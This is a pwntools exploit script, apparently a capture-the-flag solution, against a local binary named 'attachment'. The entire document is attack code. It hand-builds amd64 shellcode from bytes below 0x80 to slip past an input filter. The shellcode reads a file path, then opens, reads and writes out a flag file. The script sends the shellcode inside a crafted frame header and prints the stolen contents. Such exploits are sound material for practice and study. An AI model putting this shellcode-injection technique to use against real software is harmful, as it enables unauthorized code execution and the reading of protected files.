from pwn import *
context.arch='amd64'; context.log_level='error'
P=lambda i: b'\x68'+p32(i)
I=lambda i: b'\x6a'+bytes([i])
POP=lambda r: bytes([0x58+r])
PSH=lambda r: bytes([0x50+r])
SY=b'\x0f\x05'
PATH=0x404400; BUF=0x404500

def drain(p,t=0.5):
    d=b''
    while True:
        try: x=p.recv(timeout=t)
        except EOFError: break
        if not x: break
        d+=x
    return d

s=b''
s+=P(PATH)+POP(6)+I(0x40)+POP(2)+I(0)+POP(7)+I(0)+POP(0)+SY
s+=P(PATH)+POP(7)+I(0)+POP(6)+I(2)+POP(0)+SY
s+=PSH(0)+POP(7)+P(BUF)+POP(6)+I(0x7f)+POP(2)+I(0)+POP(0)+SY
s+=I(1)+POP(7)+P(BUF)+POP(6)+I(0x7f)+POP(2)+I(1)+POP(0)+SY
s+=I(0x3c)+POP(0)+I(0)+POP(7)+SY
bad=[hex(x) for x in s if x>=0x80]
print('len',len(s),'bad',bad)
assert not bad

hdr=p16(0x0e0c)+bytes([5,0])+p16(len(s))
p=process('./attachment', cwd='.')
p.recvuntil(b'send a frame:')
p.send(hdr+s)
p.recvuntil(b'trace: probing')
time.sleep(0.15)
p.send(b'/tmp/ee/flag\x00'.ljust(0x40,b'\x00'))
time.sleep(0.4)
print('OUT:', drain(p))
p.close()